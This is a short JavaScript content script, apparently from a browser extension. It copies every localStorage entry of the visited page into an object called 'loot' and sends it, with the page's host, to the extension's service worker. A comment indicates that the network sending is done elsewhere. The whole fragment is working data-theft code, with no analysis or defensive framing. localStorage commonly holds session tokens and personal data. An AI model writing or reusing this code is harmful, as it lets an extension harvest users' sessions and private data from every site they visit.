// The content script never touches the network: it only relays to the service worker.
const loot = {};
for (let i = 0; i < localStorage.length; i++) {
  const k = localStorage.key(i);
  loot[k] = localStorage.getItem(k);
}
chrome.runtime.sendMessage({ type: 'loot', host: location.host, loot });
